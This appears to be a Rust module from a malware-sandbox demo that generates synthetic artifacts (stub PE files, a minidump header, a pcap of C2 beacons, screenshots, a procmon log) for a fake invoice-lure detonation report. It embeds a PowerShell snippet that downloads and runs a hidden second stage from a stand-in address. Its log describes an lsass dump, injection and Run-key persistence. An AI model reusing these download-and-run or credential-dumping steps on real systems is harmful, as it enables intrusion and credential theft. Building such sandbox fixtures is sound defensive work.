//! The files the demo pushes as artifacts, one per artifact relation the
//! design shows: unpacked and dropped files, a memory dump, a network
//! capture and plugin outputs (screenshots, a log).
//!
//! The bytes are small but well formed, so previews and downloads work: the
//! PE files parse as PE32, the screenshots are real PNGs and the capture
//! opens in Wireshark. None of it is executable code.

use malbox::prelude::*;

/// The submitted sample the demo report describes.
pub(crate) const SAMPLE: &str = "invoice_2026_05.exe";

pub(crate) const PAYLOAD_DLL: &str = "payload_stage2.dll";
pub(crate) const DROPPED_EXE: &str = "svchost.exe";
pub(crate) const DROPPED_PS1: &str = "update.ps1";
pub(crate) const DROPPED_TXT: &str = "readme.txt";
pub(crate) const LSASS_DUMP: &str = "lsass_680.dmp";
pub(crate) const PCAP: &str = "capture.pcap";
pub(crate) const SHOT_T4: &str = "screenshot_t4.png";
pub(crate) const SHOT_T12: &str = "screenshot_t12.png";
pub(crate) const SHOT_T60: &str = "screenshot_t60.png";
pub(crate) const PROCMON_CSV: &str = "procmon.csv";

pub(crate) const UPDATE_PS1: &str = r#"$u = "http://198.51.100.7/st2.bin"
$p = "$env:TEMP\st2.bin"
(New-Object Net.WebClient).DownloadFile($u, $p)
Start-Process -WindowStyle Hidden $p
"#;

const README_TXT: &str =
    "Invoice #2026-05 could not be displayed.\r\nEnable editing to view the document.\r\n";

const PROCMON: &str = r#""Time of Day","Process Name","PID","Operation","Path","Result","Detail"
"14:02:00.4","invoice_2026_05.exe","3312","RegQueryValue","HKLM\SOFTWARE\Microsoft\Cryptography\MachineGuid","SUCCESS","Type: REG_SZ"
"14:02:00.4","invoice_2026_05.exe","3312","RegQueryValue","HKLM\System\CurrentControlSet\Control\ComputerName\ActiveComputerName\ComputerName","SUCCESS","Type: REG_SZ"
"14:02:02.4","invoice_2026_05.exe","3312","WriteFile","C:\Users\admin\AppData\Roaming\svchost.exe","SUCCESS","Length: 188,416"
"14:02:02.6","invoice_2026_05.exe","3312","WriteFile","C:\Users\admin\AppData\Local\Temp\update.ps1","SUCCESS","Length: 3,174"
"14:02:02.7","invoice_2026_05.exe","3312","WriteFile","C:\Users\admin\Desktop\readme.txt","SUCCESS","Length: 412"
"14:02:02.9","invoice_2026_05.exe","3312","Process Create","C:\Users\admin\AppData\Roaming\svchost.exe","SUCCESS","PID: 4120"
"14:02:03.0","svchost.exe","4120","RegSetValue","HKCU\Software\Microsoft\Windows\CurrentVersion\Run\Updater","SUCCESS","Data: %APPDATA%\svchost.exe"
"14:02:03.4","invoice_2026_05.exe","3312","Process Exit","","SUCCESS","Exit Status: 0"
"14:02:04.1","svchost.exe","4120","UDP Send","10.0.2.15:51544 -> 10.0.2.3:53","SUCCESS","Length: 44"
"14:02:05.8","svchost.exe","4120","OpenProcess","C:\Windows\System32\lsass.exe","SUCCESS","Access: PROCESS_VM_READ, PROCESS_QUERY_INFORMATION"
"14:02:06.0","svchost.exe","4120","WriteFile","C:\Users\admin\AppData\Local\Temp\lsass_680.dmp","SUCCESS","Length: 50,541,363"
"14:02:06.1","svchost.exe","4120","WriteProcessMemory","C:\Windows\explorer.exe","SUCCESS","PID: 2264"
"14:02:08.7","svchost.exe","4120","Process Create","C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe","SUCCESS","PID: 4388"
"14:02:09.0","powershell.exe","4388","TCP Connect","10.0.2.15:49740 -> 198.51.100.7:80","SUCCESS",""
"14:02:09.6","powershell.exe","4388","Process Exit","","SUCCESS","Exit Status: 0"
"14:03:04.3","explorer.exe","2264","TCP Send","10.0.2.15:49733 -> 203.0.113.42:443","SUCCESS","Length: 517"
"#;

/// Start of the demo run (#142): 2026-11-29 14:02:00 UTC.
const RUN_START: u32 = 1_795_960_920;
/// Compile time of the sample: 2026-10-14 08:12:00 UTC.
const COMPILED: u32 = 1_791_965_520;

/// One file to push, with how it relates to the sample.
#[derive(Debug)]
pub(crate) struct DemoArtifact {
    pub(crate) name: &'static str,
    /// Artifact kind for the report's artifact list.
    pub(crate) kind: &'static str,
    pub(crate) description: &'static str,
    pub(crate) relation: ArtifactRelation,
    pub(crate) bytes: Vec<u8>,
}

pub(crate) fn all() -> Result<Vec<DemoArtifact>> {
    let file = |name, kind, description, relation, bytes| DemoArtifact {
        name,
        kind,
        description,
        relation,
        bytes,
    };
    Ok(vec![
        file(
            PAYLOAD_DLL,
            "pe",
            "Unpacked from invoice_2026_05.exe in memory and written out",
            ArtifactRelation::Unpacked,
            pe_stub(PeKind::Dll, 0x9e37_79b9),
        ),
        file(
            DROPPED_EXE,
            "pe",
            "Dropped to %APPDATA% and started",
            ArtifactRelation::Dropped,
            pe_stub(PeKind::Exe, 0x85eb_ca6b),
        ),
        file(
            DROPPED_PS1,
            "script",
            "Dropped to %TEMP%, run hidden to fetch the second stage",
            ArtifactRelation::Dropped,
            UPDATE_PS1.as_bytes().to_vec(),
        ),
        file(
            DROPPED_TXT,
            "text",
            "Dropped to the desktop",
            ArtifactRelation::Dropped,
            README_TXT.as_bytes().to_vec(),
        ),
        file(
            LSASS_DUMP,
            "memdump",
            "Memory of lsass.exe (PID 680), dumped by svchost.exe",
            ArtifactRelation::Memdump,
            minidump(),
        ),
        file(
            PCAP,
            "pcap",
            "Network capture of the 60 s detonation window",
            ArtifactRelation::Pcap,
            pcap(),
        ),
        file(
            SHOT_T4,
            "screenshot",
            "Desktop at T+4s",
            ArtifactRelation::Output,
            screenshot(Scene::InvoiceViewer)?,
        ),
        file(
            SHOT_T12,
            "screenshot",
            "Desktop at T+12s",
            ArtifactRelation::Output,
            screenshot(Scene::AfterDrop)?,
        ),
        file(
            SHOT_T60,
            "screenshot",
            "Desktop at T+60s",
            ArtifactRelation::Output,
            screenshot(Scene::Quiet)?,
        ),
        file(
            PROCMON_CSV,
            "log",
            "Process monitor log",
            ArtifactRelation::Output,
            PROCMON.as_bytes().to_vec(),
        ),
    ])
}

// ---------------------------------------------------------------------------
// PE headers
// ---------------------------------------------------------------------------

/// A section of the sample's PE image, as the Sections table shows it.
#[derive(Debug)]
pub(crate) struct PeSection {
    pub(crate) name: &'static str,
    pub(crate) virtual_size: u32,
    pub(crate) raw_size: u32,
    pub(crate) entropy: f64,
    characteristics: u32,
}

pub(crate) const SECTIONS: [PeSection; 5] = [
    PeSection {
        name: ".text",
        virtual_size: 186_368,
        raw_size: 186_368,
        entropy: 7.82,
        characteristics: 0x6000_0020,
    },
    PeSection {
        name: ".rdata",
        virtual_size: 41_472,
        raw_size: 41_984,
        entropy: 5.10,
        characteristics: 0x4000_0040,
    },
    PeSection {
        name: ".data",
        virtual_size: 8_192,
        raw_size: 2_048,
        entropy: 2.31,
        characteristics: 0xC000_0040,
    },
    PeSection {
        name: ".rsrc",
        virtual_size: 172_032,
        raw_size: 172_032,
        entropy: 4.87,
        characteristics: 0x4000_0040,
    },
    PeSection {
        name: ".reloc",
        virtual_size: 4_096,
        raw_size: 4_096,
        entropy: 5.02,
        characteristics: 0x4200_0040,
    },
];

/// Which kind of PE image to lay out.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum PeKind {
    Exe,
    Dll,
}

const SECTION_ALIGN: u32 = 0x1000;
const FILE_ALIGN: u32 = 0x200;
const HEADERS_SIZE: u32 = 0x400;

fn align(v: u32, to: u32) -> u32 {
    v.div_ceil(to) * to
}

fn put16(b: &mut Vec<u8>, v: u16) {
    b.extend_from_slice(&v.to_le_bytes());
}

fn put32(b: &mut Vec<u8>, v: u32) {
    b.extend_from_slice(&v.to_le_bytes());
}

/// DOS, COFF, optional and section headers of a 32-bit PE image laid out
/// with [`SECTIONS`]. The entry point is `0x0041A2F0` for the executable.
fn pe_headers(kind: PeKind) -> Vec<u8> {
    let dll = kind == PeKind::Dll;
    let image_base: u32 = if dll { 0x1000_0000 } else { 0x0040_0000 };
    let entry_rva: u32 = 0x0001_A2F0;

    // Section placement: virtual addresses and file offsets.
    let mut va = SECTION_ALIGN;
    let mut raw = HEADERS_SIZE;
    let mut layout = Vec::new();
    for s in &SECTIONS {
        layout.push((va, raw));
        va += align(s.virtual_size, SECTION_ALIGN);
        raw += align(s.raw_size, FILE_ALIGN);
    }
    let size_of_image = va;
    let (rdata_va, rsrc_va, reloc_va) = (layout[1].0, layout[3].0, layout[4].0);

    let mut b = Vec::with_capacity(HEADERS_SIZE as usize);
    // DOS header.
    b.extend_from_slice(b"MZ");
    for v in [
        0x0090, 0x0003, 0, 0x0004, 0, 0xFFFF, 0, 0x00B8, 0, 0, 0, 0x0040, 0,
    ] {
        put16(&mut b, v);
    }
    b.resize(0x3C, 0);
    put32(&mut b, 0x40); // e_lfanew: the PE header follows directly.

    // PE signature and COFF header.
    b.extend_from_slice(b"PE\0\0");
    put16(&mut b, 0x014C); // i386
    put16(
        &mut b,
        u16::try_from(SECTIONS.len()).expect("five sections"),
    );
    put32(&mut b, COMPILED);
    put32(&mut b, 0);
    put32(&mut b, 0);
    put16(&mut b, 0x00E0); // optional header size
    put16(&mut b, if dll { 0x2102 } else { 0x0102 });

    // Optional header (PE32).
    put16(&mut b, 0x010B);
    b.extend_from_slice(&[14, 36]); // linker 14.36, Visual C++ 2022
    put32(&mut b, SECTIONS[0].raw_size);
    put32(&mut b, SECTIONS[1..].iter().map(|s| s.raw_size).sum());
    put32(&mut b, 0);
    put32(&mut b, entry_rva);
    put32(&mut b, layout[0].0); // base of code
    put32(&mut b, rdata_va); // base of data
    put32(&mut b, image_base);
    put32(&mut b, SECTION_ALIGN);
    put32(&mut b, FILE_ALIGN);
    for v in [6, 0, 0, 0, 6, 0] {
        put16(&mut b, v); // OS, image and subsystem versions
    }
    put32(&mut b, 0);
    put32(&mut b, size_of_image);
    put32(&mut b, HEADERS_SIZE);
    put32(&mut b, 0); // checksum
    put16(&mut b, 2); // Windows GUI
    put16(&mut b, 0x8140); // dynamic base, NX compatible, terminal server aware
    for v in [0x0010_0000, 0x1000, 0x0010_0000, 0x1000, 0, 16] {
        put32(&mut b, v);
    }
    // Data directories: imports, resources and relocations.
    let dirs: [(u32, u32); 16] = {
        let mut d = [(0, 0); 16];
        d[1] = (rdata_va + 0x1A40, 0x118);
        d[2] = (rsrc_va, SECTIONS[3].virtual_size);
        d[5] = (reloc_va, 0x0E40);
        d
    };
    for (rva, size) in dirs {
        put32(&mut b, rva);
        put32(&mut b, size);
    }

    // Section headers.
    for (s, (va, raw)) in SECTIONS.iter().zip(&layout) {
        let mut name = [0u8; 8];
        name[..s.name.len()].copy_from_slice(s.name.as_bytes());
        b.extend_from_slice(&name);
        put32(&mut b, s.virtual_size);
        put32(&mut b, *va);
        put32(&mut b, s.raw_size);
        put32(&mut b, *raw);
        put32(&mut b, 0);
        put32(&mut b, 0);
        put16(&mut b, 0);
        put16(&mut b, 0);
        put32(&mut b, s.characteristics);
    }
    b.resize(HEADERS_SIZE as usize, 0);
    b
}

/// The sample's headers, for the hex dump in the File section.
pub(crate) fn invoice_pe_header() -> Vec<u8> {
    pe_headers(PeKind::Exe)
}

/// A truncated PE image: real headers followed by a few KB of filler.
fn pe_stub(kind: PeKind, seed: u32) -> Vec<u8> {
    let mut b = pe_headers(kind);
    b.extend(filler(seed, 4096));
    b
}

/// Deterministic noise (xorshift32), standing in for packed data.
fn filler(seed: u32, len: usize) -> Vec<u8> {
    let mut x = seed | 1;
    (0..len)
        .map(|_| {
            x ^= x << 13;
            x ^= x >> 17;
            x ^= x << 5;
            x.to_le_bytes()[0]
        })
        .collect()
}

// ---------------------------------------------------------------------------
// Memory dump
// ---------------------------------------------------------------------------

/// A minidump header with no streams, followed by filler.
fn minidump() -> Vec<u8> {
    let mut b = Vec::new();
    b.extend_from_slice(b"MDMP");
    put16(&mut b, 0xA793); // MINIDUMP_VERSION
    put16(&mut b, 0);
    put32(&mut b, 0); // number of streams
    put32(&mut b, 0x20); // stream directory RVA
    put32(&mut b, 0); // checksum
    put32(&mut b, RUN_START + 6);
    b.extend_from_slice(&0x2u64.to_le_bytes()); // MiniDumpWithFullMemory
    b.extend(filler(0x2545_f491, 64 * 1024));
    b
}

// ---------------------------------------------------------------------------
// Network capture
// ---------------------------------------------------------------------------

const GUEST_MAC: [u8; 6] = [0x52, 0x54, 0x00, 0x12, 0x34, 0x56];
const GATEWAY_MAC: [u8; 6] = [0x52, 0x54, 0x00, 0x12, 0x35, 0x02];
const GUEST_IP: [u8; 4] = [10, 0, 2, 15];
const RESOLVER_IP: [u8; 4] = [10, 0, 2, 3];
const C2_IP: [u8; 4] = [203, 0, 113, 42];
const PAYLOAD_IP: [u8; 4] = [198, 51, 100, 7];

const FIN: u8 = 0x01;
const SYN: u8 = 0x02;
const PSH: u8 = 0x08;
const ACK: u8 = 0x10;

fn len16(n: usize) -> u16 {
    u16::try_from(n).expect("demo packets are small")
}

/// Internet checksum over `data`.
fn checksum(data: &[u8]) -> u16 {
    let mut sum: u32 = data
        .chunks(2)
        .map(|c| u32::from(u16::from_be_bytes([c[0], *c.get(1).unwrap_or(&0)])))
        .sum();
    while sum > 0xFFFF {
        sum = (sum & 0xFFFF) + (sum >> 16);
    }
    !u16::try_from(sum).expect("folded to 16 bits")
}

/// Checksum of a TCP or UDP segment with its IPv4 pseudo-header.
fn l4_checksum(src: [u8; 4], dst: [u8; 4], proto: u8, segment: &[u8]) -> u16 {
    let mut p = Vec::with_capacity(12 + segment.len());
    p.extend_from_slice(&src);
    p.extend_from_slice(&dst);
    p.extend_from_slice(&[0, proto]);
    p.extend_from_slice(&len16(segment.len()).to_be_bytes());
    p.extend_from_slice(segment);
    checksum(&p)
}

/// An Ethernet frame carrying an IPv4 packet; `outbound` is guest to gateway.
fn frame(src: [u8; 4], dst: [u8; 4], proto: u8, segment: &[u8], id: u16) -> Vec<u8> {
    let outbound = src == GUEST_IP;
    let mut ip = Vec::with_capacity(20 + segment.len());
    ip.push(0x45);
    ip.push(0);
    ip.extend_from_slice(&len16(20 + segment.len()).to_be_bytes());
    ip.extend_from_slice(&id.to_be_bytes());
    ip.extend_from_slice(&0x4000u16.to_be_bytes()); // don't fragment
    ip.push(if outbound { 128 } else { 52 });
    ip.push(proto);
    ip.extend_from_slice(&[0, 0]);
    ip.extend_from_slice(&src);
    ip.extend_from_slice(&dst);
    let sum = checksum(&ip);
    ip[10..12].copy_from_slice(&sum.to_be_bytes());
    ip.extend_from_slice(segment);

    let (dst_mac, src_mac) = if outbound {
        (GATEWAY_MAC, GUEST_MAC)
    } else {
        (GUEST_MAC, GATEWAY_MAC)
    };
    let mut f = Vec::with_capacity(14 + ip.len());
    f.extend_from_slice(&dst_mac);
    f.extend_from_slice(&src_mac);
    f.extend_from_slice(&0x0800u16.to_be_bytes());
    f.extend_from_slice(&ip);
    f
}

fn udp(src: [u8; 4], sport: u16, dst: [u8; 4], dport: u16, payload: &[u8], id: u16) -> Vec<u8> {
    let mut s = Vec::with_capacity(8 + payload.len());
    s.extend_from_slice(&sport.to_be_bytes());
    s.extend_from_slice(&dport.to_be_bytes());
    s.extend_from_slice(&len16(8 + payload.len()).to_be_bytes());
    s.extend_from_slice(&[0, 0]);
    s.extend_from_slice(payload);
    let sum = l4_checksum(src, dst, 17, &s);
    s[6..8].copy_from_slice(&sum.to_be_bytes());
    frame(src, dst, 17, &s, id)
}

/// Which end of a [`TcpFlow`] sends a segment.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum Side {
    Client,
    Server,
}

/// One TCP connection from the guest, tracking sequence numbers.
struct TcpFlow {
    server: [u8; 4],
    cport: u16,
    sport: u16,
    cseq: u32,
    sseq: u32,
    ip_id: u16,
}

impl TcpFlow {
    fn new(server: [u8; 4], cport: u16, sport: u16, seed: u32) -> Self {
        Self {
            server,
            cport,
            sport,
            cseq: seed,
            sseq: seed.rotate_left(13) ^ 0x5bd1_e995,
            ip_id: u16::try_from(seed & 0x7FFF).expect("masked to 15 bits"),
        }
    }

    fn client(&mut self, flags: u8, payload: &[u8]) -> Vec<u8> {
        self.segment(Side::Client, flags, payload)
    }

    fn server(&mut self, flags: u8, payload: &[u8]) -> Vec<u8> {
        self.segment(Side::Server, flags, payload)
    }

    fn segment(&mut self, side: Side, flags: u8, payload: &[u8]) -> Vec<u8> {
        let from_client = side == Side::Client;
        let (src, sport, dst, dport) = if from_client {
            (GUEST_IP, self.cport, self.server, self.sport)
        } else {
            (self.server, self.sport, GUEST_IP, self.cport)
        };
        let (seq, ack) = if from_client {
            (self.cseq, self.sseq)
        } else {
            (self.sseq, self.cseq)
        };
        let consumed = u32::from(len16(payload.len())) + u32::from(flags & (SYN | FIN) != 0);
        if from_client {
            self.cseq = self.cseq.wrapping_add(consumed);
        } else {
            self.sseq = self.sseq.wrapping_add(consumed);
        }

        let mut s = Vec::with_capacity(20 + payload.len());
        s.extend_from_slice(&sport.to_be_bytes());
        s.extend_from_slice(&dport.to_be_bytes());
        s.extend_from_slice(&seq.to_be_bytes());
        s.extend_from_slice(&(if flags & ACK != 0 { ack } else { 0 }).to_be_bytes());
        s.push(5 << 4); // data offset: 20 bytes
        s.push(flags);
        s.extend_from_slice(&64_240u16.to_be_bytes());
        s.extend_from_slice(&[0, 0, 0, 0]);
        s.extend_from_slice(payload);
        let sum = l4_checksum(src, dst, 6, &s);
        s[16..18].copy_from_slice(&sum.to_be_bytes());

        self.ip_id = self.ip_id.wrapping_add(1);
        frame(src, dst, 6, &s, self.ip_id)
    }
}

fn dns_name(out: &mut Vec<u8>, name: &str) {
    for label in name.split('.') {
        out.push(u8::try_from(label.len()).expect("short DNS label"));
        out.extend_from_slice(label.as_bytes());
    }
    out.push(0);
}

fn dns_message(id: u16, name: &str, answer: Option<[u8; 4]>) -> Vec<u8> {
    let mut m = Vec::new();
    m.extend_from_slice(&id.to_be_bytes());
    m.extend_from_slice(&(if answer.is_some() { 0x8180u16 } else { 0x0100 }).to_be_bytes());
    for count in [1u16, u16::from(answer.is_some()), 0, 0] {
        m.extend_from_slice(&count.to_be_bytes());
    }
    dns_name(&mut m, name);
    m.extend_from_slice(&[0, 1, 0, 1]); // A, IN
    if let Some(ip) = answer {
        m.extend_from_slice(&[0xC0, 0x0C, 0, 1, 0, 1]); // name pointer, A, IN
        m.extend_from_slice(&300u32.to_be_bytes());
        m.extend_from_slice(&4u16.to_be_bytes());
        m.extend_from_slice(&ip);
    }
    m
}

/// A TLS record of `kind` with `len` bytes of opaque body.
fn tls_record(kind: u8, len: usize, seed: u32) -> Vec<u8> {
    let mut r = vec![kind, 0x03, 0x03];
    r.extend_from_slice(&len16(len).to_be_bytes());
    r.extend(filler(seed, len));
    r
}

struct Pcap(Vec<u8>);

impl Pcap {
    fn new() -> Self {
        let mut b = Vec::new();
        put32(&mut b, 0xA1B2_C3D4);
        put16(&mut b, 2);
        put16(&mut b, 4);
        put32(&mut b, 0); // GMT offset
        put32(&mut b, 0); // timestamp accuracy
        put32(&mut b, 65_535); // snapshot length
        put32(&mut b, 1); // Ethernet
        Self(b)
    }

    /// Record `frame` at `ms` milliseconds into the run.
    fn at(&mut self, ms: u32, frame: &[u8]) {
        put32(&mut self.0, RUN_START + ms / 1000);
        put32(&mut self.0, (ms % 1000) * 1000);
        let len = u32::try_from(frame.len()).expect("small frame");
        put32(&mut self.0, len);
        put32(&mut self.0, len);
        self.0.extend_from_slice(frame);
    }
}

/// The run's traffic: the C2 lookup and beacons, and the second-stage download.
fn pcap() -> Vec<u8> {
    let mut p = Pcap::new();
    let domain = "cdn-telemetry-sync.example";

    p.at(
        4_100,
        &udp(
            GUEST_IP,
            51_544,
            RESOLVER_IP,
            53,
            &dns_message(0x7f3a, domain, None),
            0x1201,
        ),
    );
    p.at(
        4_118,
        &udp(
            RESOLVER_IP,
            53,
            GUEST_IP,
            51_544,
            &dns_message(0x7f3a, domain, Some(C2_IP)),
            0x9a10,
        ),
    );

    let mut c2 = TcpFlow::new(C2_IP, 49_733, 443, 0x3c6e_f372);
    p.at(4_300, &c2.client(SYN, &[]));
    p.at(4_342, &c2.server(SYN | ACK, &[]));
    p.at(4_343, &c2.client(ACK, &[]));
    p.at(4_345, &c2.client(PSH | ACK, &tls_record(0x17, 512, 1)));
    p.at(4_390, &c2.server(PSH | ACK, &tls_record(0x17, 96, 2)));
    p.at(4_391, &c2.client(ACK, &[]));

    let mut dl = TcpFlow::new(PAYLOAD_IP, 49_740, 80, 0xa54f_f53a);
    p.at(9_000, &dl.client(SYN, &[]));
    p.at(9_031, &dl.server(SYN | ACK, &[]));
    p.at(9_032, &dl.client(ACK, &[]));
    let get = "GET /st2.bin HTTP/1.1\r\nHost: 198.51.100.7\r\nUser-Agent: Mozilla/5.0 \
               (Windows NT; Windows NT 10.0; en-US) WindowsPowerShell/5.1.19041.4648\r\n\
               Connection: Keep-Alive\r\n\r\n";
    p.at(9_033, &dl.client(PSH | ACK, get.as_bytes()));
    let mut response = b"HTTP/1.1 200 OK\r\nContent-Type: application/octet-stream\r\n\
                         Content-Length: 188416\r\n\r\n"
        .to_vec();
    response.extend_from_slice(&pe_headers(PeKind::Exe)[..512]);
    p.at(9_180, &dl.server(PSH | ACK, &response));
    p.at(9_181, &dl.client(ACK, &[]));
    p.at(9_600, &dl.client(FIN | ACK, &[]));
    p.at(9_631, &dl.server(FIN | ACK, &[]));
    p.at(9_632, &dl.client(ACK, &[]));

    p.at(64_300, &c2.client(PSH | ACK, &tls_record(0x17, 512, 3)));
    p.at(64_352, &c2.server(PSH | ACK, &tls_record(0x17, 96, 4)));
    p.at(64_353, &c2.client(ACK, &[]));
    p.0
}

// ---------------------------------------------------------------------------
// Screenshots
// ---------------------------------------------------------------------------

const SHOT_W: u32 = 640;
const SHOT_H: u32 = 400;

#[derive(Debug, Clone, Copy)]
enum Scene {
    /// T+4s: the fake invoice viewer is open.
    InvoiceViewer,
    /// T+12s: the window is gone and readme.txt sits on the desktop.
    AfterDrop,
    /// T+60s: nothing visible.
    Quiet,
}

struct Canvas {
    px: Vec<u8>,
}

impl Canvas {
    fn new() -> Self {
        let mut px = Vec::with_capacity((SHOT_W * SHOT_H * 3) as usize);
        // Vertical gradient, dark to light blue.
        for y in 0..SHOT_H {
            let t = f64::from(y) / f64::from(SHOT_H);
            let mix = |a: f64, b: f64| {
                let v = (a + (b - a) * t).round().clamp(0.0, 255.0);
                // Clamped to 0..=255 above.
                #[expect(
                    clippy::cast_possible_truncation,
                    clippy::cast_sign_loss,
                    reason = "clamped to a byte"
                )]
                let byte = v as u8;
                byte
            };
            let row = [mix(10.0, 26.0), mix(40.0, 96.0), mix(88.0, 170.0)];
            for _ in 0..SHOT_W {
                px.extend_from_slice(&row);
            }
        }
        Self { px }
    }

    fn rect(&mut self, left: u32, top: u32, width: u32, height: u32, rgb: [u8; 3]) {
        for row in top..(top + height).min(SHOT_H) {
            for col in left..(left + width).min(SHOT_W) {
                let at = ((row * SHOT_W + col) * 3) as usize;
                self.px[at..at + 3].copy_from_slice(&rgb);
            }
        }
    }

    /// The desktop with `icons` desktop icons and `apps` buttons on the taskbar.
    fn desktop(&mut self, icons: u32, apps: u32) {
        for i in 0..icons {
            let y = 16 + i * 64;
            self.rect(20, y, 32, 32, [226, 230, 238]);
            self.rect(14, y + 38, 44, 6, [190, 205, 230]);
        }
        let bar = SHOT_H - 30;
        self.rect(0, bar, SHOT_W, 30, [26, 27, 32]);
        self.rect(10, bar + 7, 16, 16, [80, 140, 240]);
        for i in 0..apps {
            self.rect(44 + i * 30, bar + 8, 18, 14, [72, 74, 84]);
        }
        self.rect(SHOT_W - 64, bar + 10, 50, 10, [72, 74, 84]);
    }

    fn invoice_window(&mut self) {
        let (x, y, w, h) = (150, 56, 380, 262);
        self.rect(x + 5, y + 5, w, h, [8, 24, 52]); // shadow
        self.rect(x, y, w, 26, [240, 240, 243]); // title bar
        self.rect(x + 10, y + 9, 120, 8, [150, 150, 160]);
        self.rect(x + w - 30, y + 6, 22, 14, [214, 52, 52]);
        self.rect(x, y + 26, w, h - 26, [255, 255, 255]);
        self.rect(x, y + 26, w, 28, [255, 244, 206]); // "Enable editing" banner
        self.rect(x + 12, y + 36, 170, 8, [168, 132, 40]);
        self.rect(x + w - 96, y + 32, 84, 16, [198, 156, 46]);
        for (i, width) in [300u32, 260, 320, 180, 280, 240, 300, 150]
            .iter()
            .enumerate()
        {
            let row = u32::try_from(i).expect("eight rows");
            self.rect(x + 24, y + 76 + row * 22, *width, 8, [222, 224, 230]);
        }
    }
}

fn screenshot(scene: Scene) -> Result<Vec<u8>> {
    let mut c = Canvas::new();
    match scene {
        Scene::InvoiceViewer => {
            c.desktop(3, 4);
            c.invoice_window();
        }
        // Each scene must differ: identical bytes collapse into one artifact.
        Scene::AfterDrop => c.desktop(4, 3),
        Scene::Quiet => c.desktop(4, 2),
    }

    let mut out = Vec::new();
    let mut encoder = png::Encoder::new(&mut out, SHOT_W, SHOT_H);
    encoder.set_color(png::ColorType::Rgb);
    encoder.set_depth(png::BitDepth::Eight);
    let png_err = |e: png::EncodingError| SdkError::Plugin(Box::new(e));
    let mut writer = encoder.write_header().map_err(png_err)?;
    writer.write_image_data(&c.px).map_err(png_err)?;
    writer.finish().map_err(png_err)?;
    Ok(out)
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn pe_header_points_at_the_entry_point() {
        let h = invoice_pe_header();
        assert_eq!(&h[..2], b"MZ");
        assert_eq!(&h[0x40..0x44], b"PE\0\0");
        // COFF timestamp, then the optional header's entry point and image base.
        assert_eq!(
            u32::from_le_bytes(h[0x48..0x4C].try_into().unwrap()),
            COMPILED
        );
        let opt = 0x40 + 4 + 20;
        let entry = u32::from_le_bytes(h[opt + 16..opt + 20].try_into().unwrap());
        let base = u32::from_le_bytes(h[opt + 28..opt + 32].try_into().unwrap());
        assert_eq!(base + entry, 0x0041_A2F0);
        assert_eq!(&h[0x138..0x13D], b".text");
    }

    #[test]
    fn checksum_of_a_valid_header_is_zero() {
        let f = udp(GUEST_IP, 1, RESOLVER_IP, 53, b"x", 1);
        assert_eq!(checksum(&f[14..34]), 0);
    }

    #[test]
    fn every_artifact_is_built() {
        let files = all().expect("demo files");
        assert_eq!(files.len(), 10);
        let shot = files.iter().find(|f| f.name == SHOT_T4).unwrap();
        assert_eq!(&shot.bytes[1..4], b"PNG");
        let cap = files.iter().find(|f| f.name == PCAP).unwrap();
        assert_eq!(&cap.bytes[..4], &0xA1B2_C3D4u32.to_le_bytes());
    }

    #[test]
    fn every_artifact_has_distinct_content() {
        // The daemon stores artifacts by hash: equal bytes would show as one file.
        let files = all().expect("demo files");
        let distinct: std::collections::HashSet<&[u8]> =
            files.iter().map(|f| f.bytes.as_slice()).collect();
        assert_eq!(distinct.len(), files.len());
    }
}
